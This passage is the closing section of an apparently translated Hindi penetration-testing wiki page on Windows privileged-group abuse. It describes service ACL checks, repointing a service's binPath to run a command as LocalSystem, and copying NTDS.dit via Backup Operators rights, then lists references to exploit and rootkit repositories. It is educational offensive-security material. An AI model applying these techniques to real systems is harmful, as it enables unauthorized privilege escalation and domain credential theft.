सेवाओं की सूची न मिल पाने का अर्थ यह नहीं है कि किसी **ज्ञात सेवा** तक पहुँच नहीं है। Service Control Manager, सेवाओं की सूची बनाने के लिए `SC_MANAGER_ENUMERATE_SERVICE` की जाँच `SC_MANAGER_CONNECT` से अलग करता है; किसी नामित सेवा को खोलने पर उसके अपने अधिकारों की जाँच होती है, जिनमें `SERVICE_CHANGE_CONFIG` और `SERVICE_START` शामिल हैं। सामान्य `sc.exe query` विफल होने पर भी प्रभावी टोकन और उस सेवा की ACL की जाँच करें। केवल कॉन्फ़िगरेशन अधिकार होना पर्याप्त नहीं है; उच्च विशेषाधिकारों तक पहुँचना संभव है या नहीं, यह सेवा की पहचान, उसे शुरू/बंद करने के अधिकार और उपयोगी ट्रिगर पर भी निर्भर करता है। [Microsoft की सेवा पहुँच-अधिकार संदर्भ सामग्री](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) देखें।

यदि सेवा ACL इस समूह को बदलाव/शुरू करने के अधिकार देती है, तो सेवा को किसी मनमाने कमांड की ओर इंगित करें, उसे `LocalSystem` के रूप में शुरू करें और फिर मूल `binPath` बहाल करें। यदि सेवा नियंत्रण लॉक किया गया है, तो `NTDS.dit` कॉपी करने के लिए ऊपर दी गई `Backup Operators` तकनीकों का सहारा लें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [ired.team – विशेषाधिकार प्राप्त खाते और टोकन विशेषाधिकार](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – विशेषाधिकार वृद्धि के लिए SeLoadDriverPrivilege का दुरुपयोग](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – GPO अनुमतियों का दुरुपयोग](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO का दुरुपयोग, भाग 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [किलस्विच-जीयूआई – HotLoad ड्राइवर (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom रूटकिट (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – GPO और OU के लिए एक रेड टीमर की गाइड](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – ZwLoadDriver फ़ंक्शन](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — अनाम LDAP → पासवर्ड स्प्रे → SeBackupPrivilege → डोमेन एडमिन](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – परिशिष्ट C: Active Directory में संरक्षित खाते और समूह](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure लैब्स – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – डोमेन एडमिन की स्थायी पहुँच पाने के लिए AdminSDHolder का दुरुपयोग और उसमें बैकडोर जोड़ना](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Active Directory में विशेषाधिकार बढ़ाने के लिए DnsAdmins विशेषाधिकार का दुरुपयोग](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
- [16] [BloodHound – GenericAll एज के दुरुपयोग की जानकारी](https://bloodhound.specterops.io/resources/edges/generic-all)
- [17] [Undocumented NT Internals – NtLoadDriver फ़ंक्शन (Internet Archive)](https://web.archive.org/web/20200313000124/http://undocumented.ntinternals.net/index.html?page=UserMode%2FUndocumented%20Functions%2FExecutable%20Images%2FNtLoadDriver.html)
- [18] [MS-ADTS - हटाना रद्द करने के प्राधिकरण नियम](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004)
- [19] [0xdf - HTB: चेकपॉइंट](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)

{{#include ../../banners/hacktricks-training.md}}
